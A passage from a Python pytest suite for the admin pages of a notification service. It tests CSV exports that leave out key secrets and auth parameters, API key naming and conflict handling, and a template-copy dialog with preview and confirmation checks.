            "sms_senders_page",
            {"list_sms_senders": ["sms_sender"], "list_services": ["service"]},
            ["Service Name", "Alpha Service", "SMS Sender Specifics", '"{""k"":""v""}"'],
            [],
            False,
        ),
        (
            "app.ui.pages.templates",
            "templates_page",
            {"list_templates": ["template"], "list_services": ["service"], "list_communication_items": ["comm_item"]},
            ["Service Name", "Alpha Service", "Communication Item Name", "Appointments", "Line one\\nLine two"],
            [],
            True,
        ),
        (
            "app.ui.pages.users",
            "users_page",
            {"list_users": ["user"]},
            ["Pat Example", "pat@example.com", "manage_settings"],
            ["SESSION-SECRET", "Current Session ID"],
            True,
        ),
    ],
)
async def test_page_full_record_export(
    initialized_db, mock_config, mod_path, page_attr, patches, expected, forbidden, sensitive
):
    import importlib

    module = importlib.import_module(mod_path)
    models = _export_models()
    extra = [
        patch(f"{mod_path}.{fn}", new_callable=AsyncMock, return_value=[models[k] for k in keys])
        for fn, keys in patches.items()
        if hasattr(module, fn)
    ]
    _st.config = mock_config
    captured = await _capture_page_export(mod_path, getattr(module, page_attr), extra)

    assert captured["filename"].endswith(".csv")
    assert callable(captured["table_ref"])
    assert bool(captured.get("sensitive_notice")) is sensitive
    out = _export_csv(captured)
    assert len(out.strip().split("\r\n")) == 2
    for text in expected:
        assert text in out, f"{text!r} missing from {mod_path} export:\n{out}"
    for text in forbidden:
        assert text not in out, f"{text!r} leaked into {mod_path} export"


@pytest.mark.asyncio
async def test_services_table_full_record_export(initialized_db, mock_config):
    models = _export_models()
    captured: dict = {}

    def capture(rows, columns, filename, **kwargs):
        captured.update(rows=rows, filename=filename, **kwargs)

    mock_obj = MagicMock()
    mock_obj.__enter__ = Mock(return_value=mock_obj)
    mock_obj.__exit__ = Mock(return_value=False)
    mock_obj.classes = MagicMock(return_value=mock_obj)
    mock_obj.props = MagicMock(return_value=mock_obj)
    mock_obj.on = MagicMock(return_value=mock_obj)
    key = ("svc-1", "development")
    original = (_st.config, _st.state)
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    _st.service_search_query = ""
    try:
        with (
            patch("app.ui.pages.services.list_services", new_callable=AsyncMock, return_value=[models["service"]]),
            patch(
                "app.ui.pages.services.count_active_api_keys_by_service", new_callable=AsyncMock, return_value={key: 2}
            ),
            patch("app.ui.pages.services.count_templates_by_service", new_callable=AsyncMock, return_value={key: 4}),
            patch("app.ui.pages.services.count_sms_senders_by_service", new_callable=AsyncMock, return_value={key: 1}),
            patch("app.ui.pages.services.ui.table", return_value=mock_obj),
            patch("app.ui.pages.services.ui.row", return_value=mock_obj),
            patch("app.ui.pages.services.ui.button", return_value=mock_obj),
            patch("app.ui.pages.services.ui.space"),
            patch("app.ui.pages.services.add_copyable_slots"),
            patch("app.ui.pages.services.add_export_button", side_effect=capture),
        ):
            await page_services.services_table.func(lambda: None)
    finally:
        _st.config, _st.state = original

    assert captured["filename"] == "services.csv"
    assert captured["table_ref"]() is mock_obj
    lines = _export_csv(captured).strip().split("\r\n")
    header, row = lines[0].split(","), next(iter(__import__("csv").reader([lines[1]])))
    record = dict(zip(header, row))
    assert record["Name"] == "Alpha Service"
    assert (record["Active Keys"], record["Templates"], record["SMS Senders"]) == ("2", "4", "1")


@pytest.mark.asyncio
async def test_render_local_keys_export_excludes_secret(initialized_db, mock_config):
    from app.models import LocalApiKey

    local = LocalApiKey(
        id=7,
        service_id="svc-1",
        environment="development",
        key_name="Local",
        key_secret="KEY-SECRET",
        key_type="normal",
        api_key_id="key-1",
    )
    orphan = LocalApiKey(
        id=8,
        service_id="svc-1",
        environment="development",
        key_name="Orphan",
        key_secret="KEY-SECRET-2",
        key_type="test",
        api_key_id="gone",
    )
    remote = SimpleNamespace(id="key-1", expiry_date="2030-01-01T00:00:00.000", revoked=False)
    captured: dict = {}

    def capture(rows, columns, filename, **kwargs):
        captured.update(rows=rows, filename=filename, **kwargs)

    table = MagicMock()
    table.props = MagicMock(return_value=table)
    row_ctx = MagicMock()
    row_ctx.__enter__ = Mock(return_value=row_ctx)
    row_ctx.__exit__ = Mock(return_value=False)
    row_ctx.classes = MagicMock(return_value=row_ctx)
    original = _st.config
    _st.config = mock_config
    try:
        with (
            patch("app.ui.pages.settings_page.list_local_keys", new_callable=AsyncMock, return_value=[local, orphan]),
            patch("app.ui.pages.settings_page.list_api_keys", new_callable=AsyncMock, return_value=[remote]),
            patch("app.ui.pages.settings_page.build_api_key_map", return_value={"key-1": remote}),
            patch("app.ui.pages.settings_page.ui.table", return_value=table),
            patch("app.ui.pages.settings_page.ui.row", return_value=row_ctx),
            patch("app.ui.pages.settings_page.add_copyable_slots"),
            patch("app.ui.pages.settings_page.add_export_button", side_effect=capture),
        ):
            await page_settings.render_local_keys.func()
    finally:
        _st.config = original

    assert captured["filename"] == "local_api_keys.csv"
    assert captured["table_ref"]() is table
    assert captured["rows"][0]["expiry_date"] == "2030-01-01 00:00:00"
    assert captured["rows"][1]["expiry_date"] is None
    out = _export_csv(captured)
    assert "KEY-SECRET" not in out and "Key Secret" not in out
    assert "2030-01-01T00:00:00.000" in out and "Orphan" in out


class TestExportHelperEdgeCases:
    def test_model_to_export_dict_non_orm_object(self):
        obj = SimpleNamespace(id="1", name="n", _private="x", api_token="tok")
        assert helpers.model_to_export_dict(obj, extra="e") == {"id": "1", "name": "n", "extra": "e"}

    def test_bool_columns_sort_false_first(self):
        rows = [{"b": True}, {"b": False}, {"b": True}]
        cols = [{"name": "b", "field": "b"}]
        assert helpers.table_sort_order(rows, cols, {"sortBy": "b"}) == [1, 0, 2]

    def test_unknown_sort_column_keeps_order(self):
        rows = [{"n": "b"}, {"n": "a"}]
        assert helpers.table_sort_order(rows, [{"name": "n", "field": "n"}], {"sortBy": "missing"}) == [0, 1]


@pytest.mark.asyncio
async def test_inbound_numbers_table_sends_only_auth_presence(initialized_db, mock_config):
    """The auth_parameter value must never reach the browser; only whether one is set."""
    from app.models import InboundNumber

    numbers = [
        InboundNumber(id="in-1", environment="development", number="+15555550100", auth_parameter="AUTH-SECRET"),
        InboundNumber(id="in-2", environment="development", number="+15555550101", auth_parameter=None),
    ]
    _st.config = mock_config
    mod = "app.ui.pages.inbound_numbers"
    captured = await _capture_page_export(
        mod,
        page_inbound_numbers.inbound_numbers_page,
        [patch(f"{mod}.list_inbound_numbers", new_callable=AsyncMock, return_value=numbers)],
    )
    assert [r["auth_parameter_set"] for r in captured["rows"]] == [True, False]
    assert all("auth_parameter" not in r for r in captured["rows"])
    assert "AUTH-SECRET" not in json.dumps(captured["rows"], default=str)
    assert "auth_parameter" not in {c["field"] for c in captured["columns"]}


# ===================================================================
# Page closure tests: record every widget a page creates so its event
# handlers can be driven directly.
# ===================================================================


class _WidgetRecorder:
    """Stands in for NiceGUI widget factories; keeps every widget it creates."""

    def __init__(self):
        self.created: list[tuple[tuple, dict, MagicMock]] = []

    def __call__(self, *args, **kwargs):
        w = MagicMock()
        w.__enter__ = Mock(return_value=w)
        w.__exit__ = Mock(return_value=False)
        for method in ("classes", "props", "style", "on_click", "set_options", "on", "add_slot"):
            setattr(w, method, MagicMock(return_value=w))
        w.handlers = []
        w.on_value_change = MagicMock(side_effect=lambda h: w.handlers.append(h) or w)
        w.value = kwargs.get("value")
        w.text = args[0] if args and isinstance(args[0], str) else ""
        w.visible = True
        w.label_kw = kwargs.get("label")
        self.created.append((args, kwargs, w))
        return w

    def by_label(self, label):
        return next(w for _, _, w in self.created if w.label_kw == label)

    def by_text(self, text):
        return [w for args, _, w in self.created if args and args[0] == text]


@contextmanager
def _record_page(mod_path, extra=()):
    from contextlib import ExitStack

    rec = _WidgetRecorder()
    with ExitStack() as stack:
        for p in _ui_patches(mod_path, rec):
            stack.enter_context(p)
        for p in extra:
            stack.enter_context(p)
        yield rec


class TestApiKeyServicePageHandlers:
    MOD = "app.ui.pages.api_key_service"

    @pytest.fixture(autouse=True)
    def _state(self, mock_config):
        original = (_st.config, _st.state)
        _st.config = mock_config
        _st.state = SharedTestState(environment="development")
        yield
        _st.config, _st.state = original

    def _svc(self, sid, name, env="development"):
        return SimpleNamespace(id=sid, name=name, environment=env)

    async def _run(self, services, envs_for_name=(), service_by_env=None, api_keys=(), local_keys=()):
        service_by_env = service_by_env or {}
        extra = [
            patch(f"{self.MOD}.list_services", new_callable=AsyncMock, return_value=services),
            patch(
                f"{self.MOD}.list_environments_for_service_name",
                new_callable=AsyncMock,
                return_value=list(envs_for_name),
            ),
            patch(
                f"{self.MOD}.get_service_by_name",
                new_callable=AsyncMock,
                side_effect=lambda name, env: service_by_env.get(env),
            ),
            patch(f"{self.MOD}.list_api_keys", new_callable=AsyncMock, return_value=list(api_keys)),
            patch(f"{self.MOD}.list_local_keys", new_callable=AsyncMock, return_value=list(local_keys)),
        ]
        ctx = _record_page(self.MOD, extra)
        rec = ctx.__enter__()
        self._ctx = ctx
        await page_api_key_service.api_key_emails_page()
        return rec

    def teardown_method(self):
        if getattr(self, "_ctx", None):
            self._ctx.__exit__(None, None, None)

    async def test_service_options_deduplicated_by_name_and_sorted(self):
        rec = await self._run([self._svc("a", "Zeta"), self._svc("b", "Alpha"), self._svc("c", "Zeta", "staging")])
        select = rec.by_label("Service (by name)")
        select.set_options.assert_called_once_with({"Alpha": "Alpha", "Zeta": "Zeta"})
        assert select.value is None

    async def test_no_service_selected_prompts_for_one(self):
        rec = await self._run([])
        select = rec.by_label("Service (by name)")
        await select.handlers[0]()
        status = rec.by_text("Select a service to see available environments")[0]
        assert status.text == "Select a service to see available environments"
        assert status.visible is True

    async def test_service_without_environments(self):
        rec = await self._run([self._svc("a", "Alpha")], envs_for_name=[])
        select = rec.by_label("Service (by name)")
        select.value = "Alpha"
        await select.handlers[0]()
        status = rec.by_text("Select a service to see available environments")[0]
        assert status.text == "No environments found for this service"

    async def test_env_checkboxes_reflect_availability(self):
        rec = await self._run([self._svc("a", "Alpha")], envs_for_name=["development"])
        select = rec.by_label("Service (by name)")
        select.value = "Alpha"
        await select.handlers[0]()
        dev = rec.by_text("Development")[0]
        staging = rec.by_text("Staging")[0]
        assert dev.value is True  # available and the current environment
        assert staging.value is False
        staging.props.assert_any_call("disable")
        staging.classes.assert_any_call("opacity-50")
        assert len(dev.handlers) == 1 and staging.handlers == []

    async def test_key_name_preview_and_conflicts(self):
        dev_svc = self._svc("svc-dev", "Alpha")
        stg_svc = self._svc("svc-stg", "Alpha", "staging")
        dev_name = page_api_key_service._build_key_name_for_env("development", "myapp", False, False)
        rec = await self._run(
            [dev_svc],
            envs_for_name=["development", "staging"],
            service_by_env={"development": dev_svc, "staging": stg_svc},
            api_keys=[SimpleNamespace(name=dev_name, revoked=False)],
        )
        select = rec.by_label("Service (by name)")
        rec.by_label("Key Name Prefix").value = "  MyApp "
        select.value = "Alpha"
        await select.handlers[0]()
        rec.by_text("Staging")[0].value = True

        await rec.by_text("Development")[0].handlers[0](None)

        preview = rec.by_text("Generated key names will appear here.")[0]
        assert dev_name in preview.text and "Staging:" in preview.text
        conflict = rec.by_text("")[0]
        assert conflict.visible is True
        assert "Development: " + dev_name in conflict.text
        assert "Staging" not in conflict.text  # staging's key name differs, so no clash

    async def test_revoked_and_local_keys_and_missing_service(self):
        dev_svc = self._svc("svc-dev", "Alpha")
        dev_name = page_api_key_service._build_key_name_for_env("development", "app", True, True)
        rec = await self._run(
            [dev_svc],
            envs_for_name=["development", "staging"],
            service_by_env={"development": dev_svc},  # staging service missing -> skipped
            api_keys=[SimpleNamespace(name=dev_name, revoked=True)],
            local_keys=[SimpleNamespace(key_name="something-else")],
        )
        select = rec.by_label("Service (by name)")
        rec.by_label("Key Name Prefix").value = "app"
        rec.by_text("Vets-api (UUID) key")[0].value = True
        rec.by_text("Test key (non-sending)")[0].value = True
        select.value = "Alpha"
        await select.handlers[0]()
        rec.by_text("Staging")[0].value = True
        await rec.by_text("Development")[0].handlers[0](None)
        assert rec.by_text("")[0].visible is False  # revoked key is not a conflict

    async def test_local_key_conflict(self):
        dev_svc = self._svc("svc-dev", "Alpha")
        dev_name = page_api_key_service._build_key_name_for_env("development", "app", False, False)
        rec = await self._run(
            [dev_svc],
            envs_for_name=["development"],
            service_by_env={"development": dev_svc},
            local_keys=[SimpleNamespace(key_name=dev_name)],
        )
        select = rec.by_label("Service (by name)")
        rec.by_label("Key Name Prefix").value = "app"
        select.value = "Alpha"
        await select.handlers[0]()
        assert rec.by_text("")[0].visible is True

    async def test_blank_prefix_clears_preview(self):
        rec = await self._run([self._svc("a", "Alpha")], envs_for_name=["development"])
        select = rec.by_label("Service (by name)")
        select.value = "Alpha"
        await select.handlers[0]()
        preview = rec.by_text("Generated key names will appear here.")[0]
        assert preview.text == "Generated key names will appear here."
        assert rec.by_text("")[0].visible is False


@pytest.mark.asyncio
async def test_send_page_loads_sms_senders_for_sms_templates(initialized_db, mock_config):
    mod = "app.ui.pages.send"
    senders = [
        SimpleNamespace(id="s1", sms_sender="12345", is_default=True),
        SimpleNamespace(id="s2", sms_sender="67890", is_default=False),
    ]
    mock_senders = AsyncMock(return_value=senders)
    original = (_st.config, _st.state)
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    try:
        with _record_page(
            mod,
            [
                patch(f"{mod}.list_services", new_callable=AsyncMock, return_value=[]),
                patch(f"{mod}.list_local_keys", new_callable=AsyncMock, return_value=[]),
                patch(f"{mod}.list_api_keys", new_callable=AsyncMock, return_value=[]),
                patch(f"{mod}.list_templates", new_callable=AsyncMock, return_value=[]),
                patch(f"{mod}.list_sms_senders", mock_senders),
            ],
        ) as rec:
            await page_send.send_page()
            rec.by_label("Service").value = "svc-1"
            type_toggle = next(w for args, _, w in rec.created if args and args[0] == {"email": "Email", "sms": "SMS"})
            type_toggle.value = "sms"
            sender_select = rec.by_label("SMS Sender (optional)")
            await rec.by_label("Service").handlers[0]()
    finally:
        _st.config, _st.state = original

    mock_senders.assert_awaited_once_with("svc-1", environment="development")
    sender_select.set_options.assert_called_with({"s1": "12345 (default)", "s2": "67890"})
    sender_select.set_visibility.assert_called_with(True)


@pytest.mark.asyncio
async def test_ensure_admin_auth_names_missing_fields():
    label = MagicMock()
    with (
        patch.object(_st, "has_admin_auth", new_callable=AsyncMock, return_value=False),
        patch.object(_st, "get_missing_credentials", new_callable=AsyncMock, return_value=["username", "password"]),
        patch("app.ui.state.safe_notify") as mock_notify,
    ):
        assert await _st.ensure_admin_auth("staging", label) is False
    assert label.text.startswith("Missing username and password for staging.")
    mock_notify.assert_called_once_with(label.text, color="warning")


@pytest.mark.asyncio
@pytest.mark.parametrize("healthy", [True, False])
async def test_check_api_online_returns_healthcheck_result(healthy):
    api = MagicMock()
    api.healthcheck = AsyncMock(return_value=healthy)
    original = _st.config.use_mock_api
    _st.config.use_mock_api = False
    try:
        with patch.object(_st, "build_api_client", new_callable=AsyncMock, return_value=api):
            assert await _st.check_api_online("development") is healthy
    finally:
        _st.config.use_mock_api = original


class TestTemplateCopyDialog:
    """Drives the Copy Templates dialog in mock mode. Its handlers are pragma: no cover, so this is the check."""

    MOD = "app.ui.pages.templates"

    @pytest.fixture(autouse=True)
    def _state(self, mock_config):
        original = (_st.config, _st.state)
        _st.config = mock_config
        _st.state = SharedTestState(environment="development")
        yield
        _st.config, _st.state = original
        _st._active_api_clients.clear()

    @pytest.fixture
    async def rec(self, initialized_db, tmp_path):
        from functools import partial

        from app.ui.template_copy_helpers import execute_copy

        services = [
            SimpleNamespace(id="svc-1", name="Source Svc", environment="development"),
            SimpleNamespace(id="svc-2", name="Target Svc", environment="development"),
        ]
        source_rows = [
            SimpleNamespace(
                id="tmpl-email-1", name="Welcome Email", template_type="email", archived=False, hidden=False
            ),
            SimpleNamespace(id="old", name="Old", template_type="email", archived=True, hidden=False),
        ]
        original_get_templates = MockNotificationAPI.get_templates

        async def get_templates(api, service_id):
            # Empty target, so the mock's fixed source templates are not name clashes.
            return await original_get_templates(api, service_id) if service_id == "svc-1" else []

        self.upsert = AsyncMock()
        self.audit_dir = tmp_path / "copies"
        extra = [
            patch(f"{self.MOD}.list_services", new_callable=AsyncMock, return_value=services),
            patch(
                f"{self.MOD}.list_templates",
                new_callable=AsyncMock,
                side_effect=lambda svc=None, _type=None, environment=None: source_rows if svc == "svc-1" else [],
            ),
            patch(f"{self.MOD}.upsert_templates", self.upsert),
            patch(f"{self.MOD}.refresh_if_needed", new_callable=AsyncMock),
            patch(f"{self.MOD}.execute_copy", partial(execute_copy, directory=str(self.audit_dir))),
            patch.object(MockNotificationAPI, "get_templates", get_templates),
        ]
        with _record_page(self.MOD, extra) as recorder:
            await page_templates.templates_page()
            yield recorder

    @staticmethod
    def _button_handler(rec, text):
        (button,) = rec.by_text(text)
        return button.on_click.call_args[0][0]

    @staticmethod
    def _last_notify():
        return page_templates.ui.notify.call_args[0][0]

    async def _preview(self, rec):
        open_dialog = next(kw["on_click"] for args, kw, _ in rec.created if args and args[0] == "Copy Templates")
        await open_dialog()
        env = rec.by_label("Environment")
        env.set_options.assert_called_with(["development", "staging"])
        env.value = "development"
        await env.handlers[0](None)
        source = rec.by_label("Source service")
        source.value = "svc-1"
        await source.handlers[0](None)
        ids = rec.by_label("Templates to copy")
        ids.set_options.assert_called_with({"tmpl-email-1": "Welcome Email (email)"})  # archived excluded
        ids.value = ["tmpl-email-1"]
        rec.by_label("Target service").value = "svc-2"
        await self._button_handler(rec, "Preview (makes no changes)")()

    async def test_copy_requires_preview_and_exact_target_name(self, rec):
        execute = self._button_handler(rec, "Copy")
        confirm = rec.by_label("Type the exact target service name")

        await execute()
        assert "Run Preview again" in self._last_notify()

        await self._preview(rec)
        results_label = next(w for args, _, w in rec.created if args == ("",) and "[PLANNED]" in str(w.text))
        assert "Welcome Email" in results_label.text
        assert rec.by_text("Copy")[0].text == "Create 1 template(s) in Target Svc"

        for typed in ("", "target svc", "Source Svc"):
            confirm.value = typed
            await execute()
            assert "Type the target service name exactly" in self._last_notify()
        self.upsert.assert_not_called()

        confirm.value = "Target Svc"
        await execute()
        assert self._last_notify() == "Created 1 template(s)"
        created, env, target = self.upsert.call_args[0]
        assert (env, target) == ("development", "svc-2")
        assert created[0]["name"] == "Welcome Email" and created[0]["service"] == "svc-2"
        assert "[CREATED]" in results_label.text and "Audit record:" in results_label.text
        (audit,) = self.audit_dir.iterdir()
        assert json.loads(audit.read_text())["outcome"] == "completed"

    async def test_copy_refuses_a_selection_changed_after_preview(self, rec):
        await self._preview(rec)
        rec.by_label("Target service").value = "svc-1"
        rec.by_label("Type the exact target service name").value = "Target Svc"
        await self._button_handler(rec, "Copy")()
        assert "selection changed" in self._last_notify()
        self.upsert.assert_not_called()

    async def test_preview_refuses_dev_pointed_at_a_non_dev_host(self, rec):
        _st.config.use_mock_api = False  # mock_config points development at http://dev.test.com
        with patch.object(HttpNotificationAPI, "get_service", new_callable=AsyncMock) as get_service:
            await self._preview(rec)
        assert "only runs against https://" in self._last_notify()
        get_service.assert_not_called()

    async def test_open_without_dev_or_staging_configured(self, rec):
        _st.config.api_hosts = {"perf": "https://sandbox-api.va.gov", "production": "https://api.va.gov"}
        open_dialog = next(kw["on_click"] for args, kw, _ in rec.created if args and args[0] == "Copy Templates")
        await open_dialog()
        assert "only available in dev and staging" in self._last_notify()


@pytest.mark.asyncio
async def test_handle_permission_filter_event():
    selected = []
    with patch.object(page_services, "refresh_if_needed", new_callable=AsyncMock) as mock_refresh:
        await page_services.handle_permission_filter_event(Mock(value=["email", "sms"]), selected)
        assert selected == ["email", "sms"]
        await page_services.handle_permission_filter_event(Mock(value=None), selected)
        assert selected == []
    assert mock_refresh.await_count == 2


@pytest.mark.asyncio
async def test_services_table_filters_by_permissions(initialized_db, mock_config):
    original, original_state = _st.config, _st.state
    _st.config = mock_config
    _st.state = SharedTestState(environment="development")
    rows = [
        Mock(id="a", environment="development", permissions='["email", "sms"]'),
        Mock(id="b", environment="development", permissions='["email"]'),
    ]
    mock_obj = MagicMock()
    mock_obj.__enter__ = Mock(return_value=mock_obj)
    mock_obj.__exit__ = Mock(return_value=False)
    mock_obj.classes = MagicMock(return_value=mock_obj)
    mock_obj.props = MagicMock(return_value=mock_obj)
    try:
        with (
            patch("app.ui.pages.services.list_services", new_callable=AsyncMock, return_value=rows),
            patch("app.ui.pages.services.count_active_api_keys_by_service", new_callable=AsyncMock, return_value={}),
            patch("app.ui.pages.services.count_templates_by_service", new_callable=AsyncMock, return_value={}),
            patch("app.ui.pages.services.count_sms_senders_by_service", new_callable=AsyncMock, return_value={}),
            patch("app.ui.pages.services.ui.table", return_value=mock_obj) as mock_table,
            patch("app.ui.pages.services.ui.row", return_value=mock_obj),
            patch("app.ui.pages.services.ui.button", return_value=mock_obj),
            patch("app.ui.pages.services.ui.space"),
            patch("app.ui.pages.services.add_copyable_slots"),
            patch("app.ui.pages.services.add_service_context_menu"),
            patch("app.ui.pages.services.add_export_button"),
        ):
            await page_services.services_table.func(lambda: None, permission_filter=["sms"])
        assert [r["id"] for r in mock_table.call_args.kwargs["rows"]] == ["a"]
    finally:
        _st.config, _st.state = original, original_state


def test_add_row_numbers_prepends_unsortable_column_excluded_from_csv():
    table = MagicMock()
    table.columns = [{"name": "id", "label": "ID", "field": "id", "sortable": True}]
    helpers.add_row_numbers(table)
    assert table.columns[0] == helpers.ROW_NUMBER_COLUMN
    assert "sortable" not in table.columns[0]
    table.add_slot.assert_called_once_with(
        "body-cell-_row_number", '<q-td :props="props">{{ props.rowIndex + 1 }}</q-td>'
    )
    assert helpers.rows_to_csv([{"id": "a"}], table.columns).splitlines()[0] == "ID"
